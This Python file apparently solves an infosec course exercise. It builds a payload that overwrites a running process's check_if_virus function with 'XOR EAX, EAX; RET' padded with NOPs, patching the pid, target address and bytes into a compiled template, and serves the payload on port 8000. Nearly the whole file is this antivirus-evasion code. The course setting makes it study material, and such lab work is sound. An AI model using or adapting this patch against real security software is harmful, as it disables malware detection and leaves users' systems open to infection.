import addresses
import evasion

import struct
from infosec.core import assemble

                
class SolutionServer(evasion.EvadeAntivirusServer):

    def get_payload(self, pid: int) -> bytes:
        """Returns a payload to replace the check_if_virus code.

        Notes:
        1. You can assume we already compiled q2.c into q2.template.
        2. Use addresses.CHECK_IF_VIRUS_CODE (and addresses.address_to_bytes).
        3. If needed, you can use infosec.core.assemble.

        Returns:
             The bytes of the payload.
        """
        PATH_TO_TEMPLATE = './q2.template'
        
        # Construct return zero instruction 
        return_zero = assemble.assemble_data("XOR EAX, EAX")
        return_zero += assemble.assemble_data("RET")
        return_zero = return_zero .rjust(4, bytes([0x90])) # Pad with NOPs on the left
        
        address = addresses.address_to_bytes(addresses.CHECK_IF_VIRUS_CODE)
        
        
        with open(PATH_TO_TEMPLATE, 'rb') as f:
            payload = bytearray(f.read())
            
        offset_to_pid = payload.find(struct.pack("<I", 0x12345678))
        offset_to_address = payload.find(struct.pack("<I", 0x11223344))
        offset_to_data = payload.find(struct.pack("<I", 0x55667788))
        
        # Patch
        payload[offset_to_pid:offset_to_pid+4] = struct.pack('<I', pid)
        payload[offset_to_address:offset_to_address+4] = address
        payload[offset_to_data:offset_to_data+4] = return_zero

        return bytes(payload)
        raise NotImplementedError()

    def print_handler(self, product: bytes):
        # WARNING: DON'T EDIT THIS FUNCTION!
        print(product.decode('latin-1'))

    def evade_antivirus(self, pid: int):
        # WARNING: DON'T EDIT THIS FUNCTION!
        self.add_payload(
            self.get_payload(pid),
            self.print_handler)


if __name__ == '__main__':
    SolutionServer().run_server(host='0.0.0.0', port=8000)
